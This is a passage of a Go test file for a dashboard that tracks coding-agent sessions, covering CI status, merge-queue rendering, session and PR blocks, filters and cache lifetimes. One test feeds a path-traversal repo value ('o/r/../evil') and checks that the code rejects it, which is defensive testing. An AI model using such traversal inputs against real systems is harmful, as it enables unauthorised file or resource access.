	if err := dashboardTmpl.ExecuteTemplate(&buf, "content", dashboardData{LedgerRows: ledger}); err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(buf.String(), `<table class="mq" style="--sess-w: 31ch">`) {
		t.Error("merge-queue table is not sized to its ledger row's session name")
	}
}

// The flip into suppression and the expiry back out of it must both repaint.
func TestViewSignature_TracksCISuppression(t *testing.T) {
	failing := dashboardData{Agents: []Agent{{SessionID: "s1", Status: statusWaiting, CI: "failing"}}}
	suppressed := dashboardData{Agents: []Agent{{SessionID: "s1", Status: statusBackground, CI: "pending"}}}
	if viewSignature(failing) == viewSignature(suppressed) {
		t.Error("signature unchanged on the flip into suppression")
	}
	// Expiry back out: same status, CI returns to failing.
	expired := dashboardData{Agents: []Agent{{SessionID: "s1", Status: statusBackground, CI: "failing"}}}
	if viewSignature(suppressed) == viewSignature(expired) {
		t.Error("signature unchanged on the expiry out of suppression")
	}
}

// The launcher marker renders once, in its own cell between CI and branch, and
// never in the session cell or the phone card's .tmuxname; an unknown launcher
// leaves that cell empty.
func TestContentTemplate_LauncherMarker(t *testing.T) {
	render := func(launcher string) string {
		d := dashboardData{Agents: []Agent{{
			SessionID: "s1", SourceApp: "app", Status: statusWaiting, Branch: "fix-152", TmuxSession: "work", Launcher: launcher,
		}}}
		var buf bytes.Buffer
		if err := dashboardTmpl.ExecuteTemplate(&buf, "content", d); err != nil {
			t.Fatal(err)
		}
		return buf.String()
	}
	for _, tc := range []struct{ launcher, marker string }{
		{"nono", `<td class="launcher" data-label="launcher"><span role="img" aria-label="nono sandbox" title="launched in the nono sandbox">🔒</span></td>`},
		{"claude", `<td class="launcher" data-label="launcher"><span role="img" aria-label="plain claude" title="launched as plain claude">🤖</span></td>`},
	} {
		html := render(tc.launcher)
		if n := strings.Count(html, tc.marker); n != 1 {
			t.Errorf("%s: launcher cell rendered %d times, want 1:\n%s", tc.launcher, n, html)
		}
		ci, launcher, branch := strings.Index(html, `class="ci `), strings.Index(html, `<td class="launcher"`), strings.Index(html, `<td class="branch"`)
		if ci < 0 || ci >= launcher || launcher >= branch {
			t.Errorf("%s: launcher cell must sit between CI and branch:\n%s", tc.launcher, html)
		}
		if !strings.Contains(html, `<span class="tmuxname"><span class="ck-sr">session </span>work</span>`) ||
			!strings.Contains(html, `title="work">work</td>`) {
			t.Errorf("%s: session name must render bare, without the marker:\n%s", tc.launcher, html)
		}
	}
	if html := render(""); !strings.Contains(html, `<td class="launcher" data-label="launcher"></td>`) {
		t.Errorf("unknown launcher must leave the launcher cell empty:\n%s", html)
	}
}

// applyBlocks relaxes a waiting/needs-you row blocked on a row that is present,
// leaves a prompt's status alone (chip only), and does nothing when the blocker
// is not in agents.
func TestApplyBlocks(t *testing.T) {
	agents := []Agent{
		{SessionID: "waiting", Status: statusWaiting, StatusRank: 0},
		{SessionID: "needs", Status: statusNeedsYou, StatusRank: 1},
		{SessionID: "approval", Status: statusApproval, StatusRank: 1},
		{SessionID: "input", Status: statusInput, StatusRank: 1},
		{SessionID: "working", Status: statusWorking, StatusRank: 5},
		{SessionID: "orphan", Status: statusWaiting, StatusRank: 0},
		{SessionID: "blocker", Branch: "fix-1235", Status: statusWorking, StatusRank: 5},
		{SessionID: "0123456789abcdef", Status: statusIdle, StatusRank: 6}, // branchless blocker
	}
	applyBlocks(agents, []Block{
		{"waiting", "blocker"}, {"needs", "blocker"}, {"approval", "blocker"}, {"input", "blocker"},
		{"working", "0123456789abcdef"}, {"orphan", "gone"}, {"working", "blocker"},
	})
	got := map[string]Agent{}
	for _, a := range agents {
		got[a.SessionID] = a
	}
	for _, id := range []string{"waiting", "needs"} {
		if a := got[id]; a.Status != statusBlocked || a.StatusRank != rankBackground || a.BlockedOn != "fix-1235" || a.BlockedOnSession != "blocker" {
			t.Errorf("%s = %q rank %d on %q/%q, want %q rank %d on fix-1235/blocker", id, a.Status, a.StatusRank, a.BlockedOn, a.BlockedOnSession, statusBlocked, rankBackground)
		}
	}
	for id, want := range map[string]string{"approval": statusApproval, "input": statusInput} {
		if a := got[id]; a.Status != want || a.BlockedOn != "fix-1235" {
			t.Errorf("%s = %q on %q, want %q kept with the chip", id, a.Status, a.BlockedOn, want)
		}
	}
	if a := got["working"]; a.Status != statusWorking || a.BlockedOn != "fix-1235" || !slices.Equal(a.BlockedAlso, []string{"01234567"}) {
		t.Errorf("working = %q on %q also %q, want working on fix-1235, the id-prefix blocker hidden behind it", a.Status, a.BlockedOn, a.BlockedAlso)
	}
	if a := got["orphan"]; a.Status != statusWaiting || a.BlockedOn != "" || a.BlockedOnSession != "" {
		t.Errorf("orphan = %q on %q, want untouched (blocker absent)", a.Status, a.BlockedOn)
	}
}

// nestOrder renders nestBlocked's result as "id:depth" in row order.
func nestOrder(agents []Agent) []string {
	var out []string
	for _, a := range agents {
		out = append(out, a.SessionID+":"+strconv.Itoa(a.NestDepth))
	}
	return out
}

func TestNestBlocked(t *testing.T) {
	cases := []struct {
		name     string
		agents   []Agent
		want     []string
		oneGroup bool // every row shares the first (root) row's GroupKey
	}{
		{"child moves under its blocker, siblings in roster order", []Agent{
			{SessionID: "b1", BlockedOnSession: "x"},
			{SessionID: "y"},
			{SessionID: "x"},
			{SessionID: "b2", BlockedOnSession: "x"},
		}, []string{"y:0", "x:0", "b1:1", "b2:1"}, false},
		{"chain nests per hop and clamps", []Agent{
			{SessionID: "d4", Branch: "b4", BlockedOnSession: "d3"},
			{SessionID: "d3", Branch: "b3", BlockedOnSession: "d2"},
			{SessionID: "d2", Branch: "b2", BlockedOnSession: "d1"},
			{SessionID: "d1", Branch: "b1", BlockedOnSession: "root"},
			{SessionID: "root", Branch: "b0"},
		}, []string{"root:0", "d1:1", "d2:2", "d3:3", "d4:3"}, true},
		{"absent blocker and PR block stay put", []Agent{
			{SessionID: "orphan", BlockedOnSession: "gone"},
			{SessionID: "pr", BlockedOn: "PR #7"},
			{SessionID: "x"},
			{SessionID: "c", BlockedOnSession: "x"},
		}, []string{"orphan:0", "pr:0", "x:0", "c:1"}, false},
		{"a cycle keeps every row", []Agent{
			{SessionID: "p", BlockedOnSession: "q"},
			{SessionID: "q", BlockedOnSession: "p"},
		}, []string{"p:0", "q:1"}, false},
		{"a self-block nests nothing", []Agent{
			{SessionID: "s", BlockedOnSession: "s"},
			{SessionID: "x"},
		}, []string{"s:0", "x:0"}, false},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			got := nestBlocked(c.agents)
			if order := nestOrder(got); !slices.Equal(order, c.want) {
				t.Errorf("nestBlocked = %v, want %v", order, c.want)
			}
			for _, a := range got {
				if c.oneGroup && a.GroupKey != got[0].GroupKey {
					t.Errorf("%s group %q, want root's %q", a.SessionID, a.GroupKey, got[0].GroupKey)
				}
			}
		})
	}
}

// A child from another branch joins its blocker's group (no divider between
// them, same pin key) without turning the lone blocker into a cluster.
func TestNestBlockedAdoptsBlockerGroup(t *testing.T) {
	got := nestBlocked([]Agent{
		{SessionID: "child", SourceApp: "app", Branch: "fix-2", BlockedOnSession: "blocker"},
		{SessionID: "other", SourceApp: "app", Branch: "fix-3"},
		{SessionID: "blocker", SourceApp: "app", Branch: "fix-1"},
	})
	if want := []string{"other:0", "blocker:0", "child:1"}; !slices.Equal(nestOrder(got), want) {
		t.Fatalf("order = %v, want %v", nestOrder(got), want)
	}
	blocker, child := got[1], got[2]
	if child.GroupKey != blocker.GroupKey || child.GroupStart || !blocker.GroupStart {
		t.Errorf("child group %q start %v, blocker group %q start %v; want child in blocker's group with no divider", child.GroupKey, child.GroupStart, blocker.GroupKey, blocker.GroupStart)
	}
	if child.Grouped || blocker.Grouped {
		t.Errorf("grouped child %v blocker %v, want neither (lone rows on their own branches)", child.Grouped, blocker.Grouped)
	}
}

// A blocker whose PR merged or closed releases the block; a queued PR or an
// empty (failed) lookup keeps it.
func TestApplyBlocksLapsesOnFinalPR(t *testing.T) {
	cases := []struct {
		blocked, status string
		blocker         Agent
		lapses          bool
	}{
		{"m", statusWaiting, Agent{SessionID: "merged", CIDone: "merged"}, true},
		{"c", statusNeedsYou, Agent{SessionID: "closed", CIDone: "closed"}, true},
		{"q", statusWaiting, Agent{SessionID: "queued", CIQueue: "2"}, false},
		{"e", statusWaiting, Agent{SessionID: "empty"}, false},
	}
	for _, c := range cases {
		agents := []Agent{{SessionID: c.blocked, Status: c.status}, c.blocker}
		applyBlocks(agents, []Block{{c.blocked, c.blocker.SessionID}})
		a := agents[0]
		if c.lapses && (a.Status != c.status || a.BlockedOn != "" || a.BlockedOnSession != "") {
			t.Errorf("%s = %q on %q/%q, want %q with no block", a.SessionID, a.Status, a.BlockedOn, a.BlockedOnSession, c.status)
		}
		if !c.lapses && (a.Status != statusBlocked || a.StatusRank != rankBackground || a.BlockedOnSession != c.blocker.SessionID) {
			t.Errorf("%s = %q rank %d on %q, want blocked/background on %q", a.SessionID, a.Status, a.StatusRank, a.BlockedOnSession, c.blocker.SessionID)
		}
	}
}

// Through the real build, a blocker whose cached CI says merged releases the
// block: applyBlocks must run after enrichCI. The open case proves the setup
// does produce a block, so the merged case cannot pass vacuously.
func TestBuildDashboardDataBlockLapsesOnMergedBlocker(t *testing.T) {
	for _, done := range []string{"", "merged"} {
		db := openTestDB(t)
		now := time.Now()
		ts := now.UTC().Format(time.RFC3339)
		insertEvent(db, Event{TS: ts, SourceApp: "x", SessionID: "blocked", Cwd: "/a", EventType: "Stop", PayloadJSON: "{}"})
		insertEvent(db, Event{TS: ts, SourceApp: "x", SessionID: "blocker", Cwd: "/b", EventType: "Stop", PayloadJSON: "{}"})
		if err := addBlock(db, "blocked", "blocker", map[string]bool{"blocked": true, "blocker": true}, now); err != nil {
			t.Fatal(err)
		}
		// Stamped an hour ahead so cwdTTL cannot lapse mid-test and gh is never run.
		ci := newCICache(nil)
		ci.m["/a"] = cwdEntry[ciResult]{at: now.Add(time.Hour)}
		ci.m["/b"] = cwdEntry[ciResult]{val: ciResult{Done: done}, at: now.Add(time.Hour)}
		r := httptest.NewRequest(http.MethodGet, "/", nil)
		data, err := buildDashboardData(r, db, ci, &peekConfig{cache: newPaneCache()}, &actionConfig{})
		if err != nil {
			t.Fatal(err)
		}
		i := slices.IndexFunc(data.Agents, func(a Agent) bool { return a.SessionID == "blocked" })
		if i < 0 {
			t.Fatalf("done=%q: blocked row missing from %+v", done, data.Agents)
		}
		a := data.Agents[i]
		if done == "" && (a.Status != statusBlocked || a.BlockedOn == "") {
			t.Errorf("done=%q: %q on %q, want blocked with a chip", done, a.Status, a.BlockedOn)
		}
		if done == "merged" && (a.Status != statusWaiting || a.BlockedOn != "") {
			t.Errorf("done=%q: %q on %q, want waiting with no chip", done, a.Status, a.BlockedOn)
		}
	}
}

// A block holds the blocker SESSION: once it ends, the block lapses, and a new
// session on the same branch does not bring it back.
func TestBlockLapsesWhenBlockerLeaves(t *testing.T) {
	db := openTestDB(t)
	now := time.Date(2026, 10, 20, 10, 0, 0, 0, time.UTC)
	ins := func(mins int, sess, branch, etype string) {
		insertEvent(db, Event{TS: now.Add(-time.Duration(mins) * time.Minute).Format(time.RFC3339), SourceApp: "x", Branch: branch, Cwd: "/w/" + branch, SessionID: sess, EventType: etype, PayloadJSON: "{}"})
	}
	ins(10, "blocked", "fix-1234", "Stop")
	ins(9, "blocker", "fix-1235", "Stop")
	if err := addBlock(db, "blocked", "blocker", map[string]bool{"blocked": true, "blocker": true}, now); err != nil {
		t.Fatal(err)
	}
	status := func() Agent {
		t.Helper()
		agents, err := agentRoster(db, 16*time.Hour, 0, now)
		if err != nil {
			t.Fatal(err)
		}
		blocks, err := listBlocks(db)
		if err != nil {
			t.Fatal(err)
		}
		applyBlocks(agents, blocks)
		for _, a := range agents {
			if a.SessionID == "blocked" {
				return a
			}
		}
		t.Fatal("blocked row missing from roster")
		return Agent{}
	}
	if a := status(); a.Status != statusBlocked {
		t.Fatalf("before = %q, want %q", a.Status, statusBlocked)
	}
	if _, err := endSessions(db, EndSelector{SessionID: "blocker"}, now); err != nil {
		t.Fatal(err)
	}
	ins(1, "successor", "fix-1235", "Stop")
	if a := status(); a.Status != statusWaiting || a.BlockedOn != "" {
		t.Errorf("after = %q on %q, want %q with no chip", a.Status, a.BlockedOn, statusWaiting)
	}
}

// The picker leads with the row's own app, then the rest alphabetically,
// keeping board order (roster before queued) within each group.
func TestBlockGroups(t *testing.T) {
	agents := []Agent{
		{SessionID: "z1", SourceApp: "zeta"},
		{SessionID: "self", SourceApp: "mine"},
		{SessionID: "a1", SourceApp: "alpha"},
		{SessionID: "m1", SourceApp: "mine"},
	}
	queued := []Agent{{SessionID: "m2", SourceApp: "mine"}, {SessionID: "a2", SourceApp: "alpha"}}
	var got []string
	for _, g := range blockGroups(agents, queued, agents[1]) {
		ids := []string{}
		for _, a := range g.Rows {
			ids = append(ids, a.SessionID)
		}
		got = append(got, g.App+":"+strings.Join(ids, ","))
	}
	want := []string{"mine:m1,m2", "alpha:a1,a2", "zeta:z1"}
	if !slices.Equal(got, want) {
		t.Errorf("blockGroups = %q, want %q", got, want)
	}
}

// The chip's ✕ and the block picker are write controls, so they render only
// with the CSRF-gated exec UI; the picker never offers the row itself, and a
// lone row gets none.
func TestContentTemplate_BlockControls(t *testing.T) {
	agents := []Agent{
		{SessionID: "blocked", Branch: "fix-1234", Status: statusBlocked, BlockedOn: "fix-1235", BlockedOnSession: "blocker"},
		{SessionID: "blocker", Branch: "fix-1235", Status: statusWaiting},
	}
	render := func(exec bool) string {
		t.Helper()
		var buf bytes.Buffer
		if err := dashboardTmpl.ExecuteTemplate(&buf, "content", dashboardData{ExecEnabled: exec, Agents: agents}); err != nil {
			t.Fatal(err)
		}
		return buf.String()
	}
	ro := render(false)
	if !strings.Contains(ro, `data-jump="blocker"`) || !strings.Contains(ro, "blocked on fix-1235") {
		t.Error("read-only board lost the block chip")
	}
	if strings.Contains(ro, `data-action="unblock"`) || strings.Contains(ro, `data-action="block"`) {
		t.Error("read-only board renders block/unblock controls")
	}
	rw := render(true)
	if !strings.Contains(rw, `data-action="unblock"`) {
		t.Error("exec board has no unblock ✕ on the chip")
	}
	agents[0].BlockedAlso = []string{"PR #7", "same window · npm"}
	if more := render(true); !strings.Contains(more, `<span class="blockmore" title="also blocked on PR #7, same window · npm">+2</span>`) || !strings.Contains(more, `title="clear all blocks"`) {
		t.Error("a row with hidden blocks lacks the chip's +2 naming them, or its ✕ clearing all")
	}
	agents[0].BlockedAlso = nil
	_, panel, _ := strings.Cut(rw, `<span class="actgroup blockform" data-session="blocked">`)
	panel, _, _ = strings.Cut(panel, "</select>")
	if !strings.Contains(panel, `value="blocker"`) || strings.Contains(panel, `value="blocked"`) {
		t.Errorf("blocked row's picker = %q, want only the other row", panel)
	}
	agents = agents[1:]
	if lone := render(true); strings.Contains(lone, "blockform") {
		t.Error("a lone row renders a block picker with nothing to block on")
	}
}

// A blocked row folded into the merge-queue table keeps its chip, so the block
// stays visible and clearable there.
func TestContentTemplate_QueuedBlockChip(t *testing.T) {
	queued := []Agent{{SessionID: "qb", Branch: "fix-1236", CIQueue: "queued", Status: statusBlocked, BlockedOn: "fix-1235", BlockedOnSession: "blocker"}}
	for _, exec := range []bool{false, true} {
		var buf bytes.Buffer
		if err := dashboardTmpl.ExecuteTemplate(&buf, "content", dashboardData{ExecEnabled: exec, QueuedAgents: queued}); err != nil {
			t.Fatal(err)
		}
		_, table, found := strings.Cut(buf.String(), `<table class="mq"`)
		if !found {
			t.Fatalf("exec=%v: no merge-queue table rendered", exec)
		}
		if !strings.Contains(table, `data-jump="blocker"`) {
			t.Errorf("exec=%v: queued blocked row has no chip", exec)
		}
		if got := strings.Contains(table, `data-action="unblock"`); got != exec {
			t.Errorf("exec=%v: unblock ✕ rendered = %v", exec, got)
		}
	}
}

// filterRows narrows every row set to source_app and branch, each alone or
// together, recomputes the dividers ("|" marks GroupStart), and leaves the
// array the roster and queue share, as splitQueued leaves them, untouched.
func TestFilterRows(t *testing.T) {
	row := func(id, app, br string) Agent { return Agent{SessionID: id, SourceApp: app, Branch: br} }
	all := []Agent{row("1", "c", "z"), row("2", "a", "x"), row("3", "a", "x"), row("4", "a", "y"), row("5", "b", "x")}
	ids := func(rows []Agent) string {
		var out []string
		for _, a := range rows {
			id := a.SessionID
			if a.GroupStart {
				id = "|" + id
			}
			out = append(out, id)
		}
		return strings.Join(out, " ")
	}
	cases := []struct{ source, branch, want string }{
		{"", "", "1 |2 3 |4 |5"},
		{"a", "", "2 3 |4"},
		{"", "x", "2 3 |5"},
		{"a", "x", "2 3"},
		{"d", "", ""},
	}
	for _, c := range cases {
		shared := slices.Concat(all, all)
		markGroups(shared[:len(all)])
		markGroups(shared[len(all):])
		before := ids(shared)
		d := dashboardData{Agents: shared[:len(all)], QueuedAgents: shared[len(all):]}
		for _, a := range all {
			d.LedgerRows = append(d.LedgerRows, ledgerRow{Agent: a})
			d.Activity = append(d.Activity, SourceCount{SourceApp: a.SourceApp, Branch: a.Branch})
		}
		d.filterRows(c.source, c.branch)
		got, n := ids(d.Agents), len(d.Agents)
		if got != c.want || len(d.QueuedAgents) != n || len(d.LedgerRows) != n || len(d.Activity) != n {
			t.Errorf("source=%q branch=%q: roster %q (want %q), queued %d, ledger %d, activity %d",
				c.source, c.branch, got, c.want, len(d.QueuedAgents), len(d.LedgerRows), len(d.Activity))
		}
		if after := ids(shared); after != before {
			t.Errorf("source=%q branch=%q: shared array %q, was %q", c.source, c.branch, after, before)
		}
	}
}

// Through the real build, the filter narrows the roster but the ledger still
// records a filtered-out queued row; the branch dropdown lists every live row's
// branch, queued ones included, plus a selected one that is not on the roster;
// event_type applies only with debug=1, where its box is.
func TestBuildDashboardDataFilters(t *testing.T) {
	db := openTestDB(t)
	now := time.Now()
	ts := now.UTC().Format(time.RFC3339)
	insertEvent(db, Event{TS: ts, SourceApp: "a", Branch: "x", SessionID: "s1", EventType: "Stop", PayloadJSON: "{}"})
	insertEvent(db, Event{TS: ts, SourceApp: "b", Branch: "y", SessionID: "s2", EventType: "Stop", PayloadJSON: "{}"})
	insertEvent(db, Event{TS: ts, SourceApp: "a", Branch: "q", SessionID: "s3", Cwd: "/q", EventType: "Stop", PayloadJSON: "{}"})
	// Older than s1's Stop, so s1's roster status is unchanged.
	insertEvent(db, Event{TS: now.Add(-time.Minute).UTC().Format(time.RFC3339), SourceApp: "a", Branch: "x", SessionID: "s1", EventType: "PreToolUse", PayloadJSON: "{}"})
	// Stamped an hour ahead so cwdTTL cannot lapse mid-test and gh is never run.
	ci := newCICache(nil)
	ci.m["/q"] = cwdEntry[ciResult]{val: ciResult{Queue: "queued", QueuePos: 1, QueueETA: now.Add(10 * time.Minute)}, at: now.Add(time.Hour)}
	l, _ := testLedger(nil)
	build := func(target string) dashboardData {
		data, err := buildDashboardData(httptest.NewRequest(http.MethodGet, target, nil), db, ci, &peekConfig{cache: newPaneCache()}, &actionConfig{ledger: l})
		if err != nil {
			t.Fatal(err)
		}
		return data
	}
	data := build("/?source_app=b&event_type=Stop")
	if len(data.Agents) != 1 || data.Agents[0].SessionID != "s2" || len(data.QueuedAgents) != 0 {
		t.Errorf("source_app=b: roster %+v, queued %+v; want only s2", data.Agents, data.QueuedAgents)
	}
	if _, ok := l.m["s3"]; !ok {
		t.Error("the ledger did not record the filtered-out queued row")
	}
	if len(data.Activity) != 1 || data.Activity[0].SourceApp != "b" {
		t.Errorf("source_app=b activity = %+v", data.Activity)
	}
	if !slices.Equal(data.Branches, []string{"q", "x", "y"}) {
		t.Errorf("branches = %v, want every live row's [q x y]", data.Branches)
	}
	if data.FilterType != "" {
		t.Errorf("event_type without debug applied as %q", data.FilterType)
	}
	if data.QueueNextETA != "" {
		t.Errorf("source_app=b QueueNextETA = %q, want none: its queued row is filtered out", data.QueueNextETA)
	}
	if data = build("/?event_type=PreToolUse"); len(data.Events) != 4 || data.QueueNextETA == "" {
		t.Errorf("unfiltered: %d events, QueueNextETA %q; want all 4 and an ETA", len(data.Events), data.QueueNextETA)
	}
	if data = build("/?event_type=PreToolUse&debug=1"); len(data.Events) != 1 {
		t.Errorf("debug event_type=PreToolUse: %d events, want 1", len(data.Events))
	}
	if data = build("/?branch=gone&event_type=Stop&debug=1"); len(data.Agents) != 0 || !slices.Equal(data.Branches, []string{"gone", "q", "x", "y"}) || data.FilterType != "Stop" {
		t.Errorf("branch=gone: roster %+v, branches %v, event_type %q", data.Agents, data.Branches, data.FilterType)
	}
}

// applyPRBlocks relaxes a waiting row while its PR is open or its lookup
// failed, lapses once the PR is merged or closed, leaves a session block's
// chip in place, and takes the tooltip from the open-PR list.
func TestApplyPRBlocks(t *testing.T) {
	now := time.Date(2026, 10, 20, 10, 0, 0, 0, time.UTC)
	finals := &cwdCache[ciResult]{m: map[string]cwdEntry[ciResult]{}, lookup: func(key string) ciResult {
		return map[string]ciResult{
			"o/r#1": {PRNumber: 1},
			"o/r#2": {PRNumber: 2, Done: "merged"},
			"o/r#3": {PRNumber: 3, Done: "closed"},
		}[key] // o/r#4: a failed lookup
	}}
	open := &cwdCache[[]openPR]{m: map[string]cwdEntry[[]openPR]{}, lookup: func(string) []openPR {
		return []openPR{{Number: 1, Title: "Land it", Author: "alice"}}
	}}
	agents := []Agent{
		{SessionID: "open", Status: statusWaiting},
		{SessionID: "merged", Status: statusWaiting},
		{SessionID: "closed", Status: statusNeedsYou, StatusRank: 1},
		{SessionID: "failed", Status: statusWaiting},
		{SessionID: "both", Status: statusBlocked, StatusRank: rankBackground, BlockedOn: "fix-1", BlockedOnSession: "x"},
		{SessionID: "evil", Status: statusWaiting},
	}
	applyPRBlocks(agents, []PRBlock{{"open", "o/r", 1}, {"merged", "o/r", 2}, {"closed", "o/r", 3}, {"failed", "o/r", 4}, {"both", "o/r", 1}, {"evil", "o/r/../evil", 1}}, finals, open, now)
	got := map[string]Agent{}
	for _, a := range agents {
		got[a.SessionID] = a
	}
	if a := got["open"]; a.Status != statusBlocked || a.StatusRank != rankBackground || a.BlockedOn != "PR #1" || a.BlockedOnRepo != "o/r" || a.BlockedOnPR != (openPR{1, "Land it", "alice"}) || a.BlockedOnSession != "" {
		t.Errorf("open = %+v, want blocked on o/r PR #1 with its title", a)
	}
	for id, want := range map[string]string{"merged": statusWaiting, "closed": statusNeedsYou} {
		if a := got[id]; a.Status != want || a.BlockedOn != "" {
			t.Errorf("%s = %q on %q, want the block lapsed and %q kept", id, a.Status, a.BlockedOn, want)
		}
	}
	if a := got["failed"]; a.Status != statusBlocked || a.BlockedOnPR != (openPR{Number: 4}) {
		t.Errorf("failed = %+v, want still blocked, untitled", a)
	}
	if a := got["both"]; a.BlockedOn != "fix-1" || a.BlockedOnPR.Number != 0 || !slices.Equal(a.BlockedAlso, []string{"PR #1"}) {
		t.Errorf("both = %+v, want the session block's chip, PR #1 hidden behind it", a)
	}
	if a := got["evil"]; a.Status != statusWaiting || a.BlockedOn != "" {
		t.Errorf("evil = %+v, want an invalid stored repo ignored", a)
	}
}

// A non-exec peer's render runs no gh pr list: its PR chip is bare and its
// rows get no picker PRs, while an exec peer's chip carries the PR's title.
func TestBuildDashboardDataOpenPRsOnlyForExecPeer(t *testing.T) {
	db := openTestDB(t)
	now := time.Now().UTC()
	insertEvent(db, Event{TS: now.Format(time.RFC3339), SourceApp: "x", SessionID: "a", Cwd: "/w/a", EventType: "Stop", PayloadJSON: "{}"})
	if err := addPRBlock(db, "a", "o/r", 7, now); err != nil {
		t.Fatal(err)
	}
	calls := 0
	cfg := &actionConfig{enabled: true, token: "tok", openPRs: &cwdCache[[]openPR]{m: map[string]cwdEntry[[]openPR]{}, lookup: func(string) []openPR {
		calls++
		return []openPR{{Number: 7, Title: "Land it"}}
	}}}
	for _, c := range []struct {
		addr      string
		wantCalls int
		wantTitle string
	}{
		{"192.168.1.5:5555", 0, ""},
		{"127.0.0.1:5555", 1, "Land it"},
	} {
		r := httptest.NewRequest(http.MethodGet, "/", nil)
		r.RemoteAddr, r.Host = c.addr, "127.0.0.1:4555"
		d, err := buildDashboardData(r, db, newCICache(nil), &peekConfig{cache: newPaneCache()}, cfg)
		if err != nil {
			t.Fatal(err)
		}
		if len(d.Agents) != 1 || d.Agents[0].BlockedOn != "PR #7" || d.Agents[0].BlockedOnPR.Title != c.wantTitle || calls != c.wantCalls {
			t.Errorf("%s: agents = %+v after %d open-PR lookups, want PR #7 titled %q after %d", c.addr, d.Agents, calls, c.wantTitle, c.wantCalls)
		}
		if c.wantCalls == 0 && d.Agents[0].BlockPRs != nil {
			t.Errorf("%s: BlockPRs = %v, want none", c.addr, d.Agents[0].BlockPRs)
		}
	}
}

// The PR chip's tooltip and the picker's PR options are hashed, so a retitled
// or newly opened PR repaints the board.
func TestViewSignature_TracksBlockPRs(t *testing.T) {
	base := dashboardData{Agents: []Agent{{SessionID: "s1", Status: statusBlocked, BlockedOn: "PR #7", BlockedOnRepo: "o/r",
		BlockedOnPR: openPR{7, "Land it", "alice"}, BlockPRs: []openPR{{Number: 8, Title: "Other"}}, BlockPRRepo: "o/r"}}}
	retitled := base
	retitled.Agents = slices.Clone(base.Agents)
	retitled.Agents[0].BlockedOnPR.Title = "Land it now"
	opened := base
	opened.Agents = slices.Clone(base.Agents)
	opened.Agents[0].BlockPRs = []openPR{{Number: 8, Title: "Other"}, {Number: 9, Title: "New"}}
	reauthored := base
	reauthored.Agents = slices.Clone(base.Agents)
	reauthored.Agents[0].BlockedOnPR.Author = "bob"
	rerepoed := base
	rerepoed.Agents = slices.Clone(base.Agents)
	rerepoed.Agents[0].BlockedOnRepo = "o/other"
	pickerRepo := base
	pickerRepo.Agents = slices.Clone(base.Agents)
	pickerRepo.Agents[0].BlockPRRepo = "o/other"
	pickerRetitled := base
	pickerRetitled.Agents = slices.Clone(base.Agents)
	pickerRetitled.Agents[0].BlockPRs = slices.Clone(base.Agents[0].BlockPRs)
	pickerRetitled.Agents[0].BlockPRs[0].Title = "Other, renamed"
	for name, d := range map[string]dashboardData{"retitled chip PR": retitled, "newly opened PR": opened,
		"chip PR author": reauthored, "chip PR repo": rerepoed, "picker repo": pickerRepo, "picker PR retitled": pickerRetitled} {
		if viewSignature(base) == viewSignature(d) {
			t.Errorf("%s: signature unchanged", name)
		}
	}
}

// The picker offers each row its repo's open PRs minus its own PR.
func TestSetBlockPRs(t *testing.T) {
	now := time.Date(2026, 10, 20, 10, 0, 0, 0, time.UTC)
	repos := &cwdCache[string]{m: map[string]cwdEntry[string]{}, lookup: func(cwd string) string {
		return map[string]string{"/w/a": "o/r", "/w/b": "o/r"}[cwd]
	}}
	open := &cwdCache[[]openPR]{m: map[string]cwdEntry[[]openPR]{}, lookup: func(string) []openPR {
		return []openPR{{Number: 7}, {Number: 8}}
	}}
	agents := []Agent{{Cwd: "/w/a", PRRepo: "o/r", PRNumber: 7}, {Cwd: "/w/b"}, {Cwd: "/w/none"}, {Cwd: "/w/a", PRRepo: "o/other", PRNumber: 7}}
	setBlockPRs(agents, repos, open, now)
	if a := agents[0]; a.BlockPRRepo != "o/r" || !slices.Equal(a.BlockPRs, []openPR{{Number: 8}}) {
		t.Errorf("own-PR row = %q %v, want o/r [#8]", a.BlockPRRepo, a.BlockPRs)
	}
	if a := agents[1]; len(a.BlockPRs) != 2 {
		t.Errorf("PR-less row = %v, want both PRs", a.BlockPRs)
	}
	if a := agents[2]; a.BlockPRRepo != "" || a.BlockPRs != nil {
		t.Errorf("non-GitHub row = %q %v, want none", a.BlockPRRepo, a.BlockPRs)
	}
	if a := agents[3]; !slices.Contains(a.BlockPRs, openPR{Number: 7}) {
		t.Errorf("other-repo PR row = %v, want #7 kept: its own PR is in another repo", a.BlockPRs)
	}
}

// ciTTL keeps a verdict that can still move for a minute, a settled open PR
// for three, and a done PR or a confirmed "no PR" for ten.
func TestCITTL(t *testing.T) {
	for _, tc := range []struct {
		r    ciResult
		want time.Duration
	}{
		{ciResult{}, cwdTTL}, // an error or unknown result
		{ciResult{State: "pending", PRNumber: 1}, cwdTTL},
		{ciResult{State: "green", Queue: "queued", PRNumber: 1}, cwdTTL},
		{ciResult{State: "ejected", PRNumber: 1}, cwdTTL},
		{ciResult{State: "green", PRNumber: 1}, 3 * time.Minute},
		{ciResult{State: "failing", PRNumber: 1}, 3 * time.Minute},
		{ciResult{State: "soft-failing", PRNumber: 1}, 3 * time.Minute},
		{ciResult{Done: "merged", PRNumber: 1}, 10 * time.Minute},
		{ciResult{Done: "closed", PRNumber: 1}, cwdTTL}, // a closed PR can be reopened
		{ciResult{NoPR: true}, 10 * time.Minute},
	} {
		if got := ciTTL(tc.r); got != tc.want {
			t.Errorf("ciTTL(%+v) = %v, want %v", tc.r, got, tc.want)
		}
	}
}

// Each entry keeps the TTL ttlFor gave it when stored; expire still stales them all.
func TestCwdCachePerEntryTTL(t *testing.T) {
	now := time.Date(2026, 11, 11, 12, 0, 0, 0, time.UTC)
	calls := map[string]int{}
	c := &cwdCache[ciResult]{m: map[string]cwdEntry[ciResult]{}, ttlFor: ciTTL, lookup: func(cwd string) ciResult {
		calls[cwd]++
		if cwd == "/done" {
			return ciResult{Done: "merged"}
		}
		return ciResult{State: "pending"}
	}}
	c.get("/done", now)
	c.get("/pending", now)
	c.get("/done", now.Add(5*time.Minute))
	c.get("/pending", now.Add(61*time.Second))
	if calls["/done"] != 1 || calls["/pending"] != 2 {
		t.Errorf("lookups = %v, want /done 1 (fresh at 5m), /pending 2 (stale at 61s)", calls)
	}
	c.expire(now.Add(5 * time.Minute))
	if c.get("/done", now.Add(5*time.Minute)); calls["/done"] != 2 {
		t.Errorf("after expire: /done looked up %d times, want 2", calls["/done"])
	}
}

// ghFailure tells a confirmed "no PR" and a rate limit (primary, secondary or a
// 429) apart from every other gh failure, a bare 403 included.
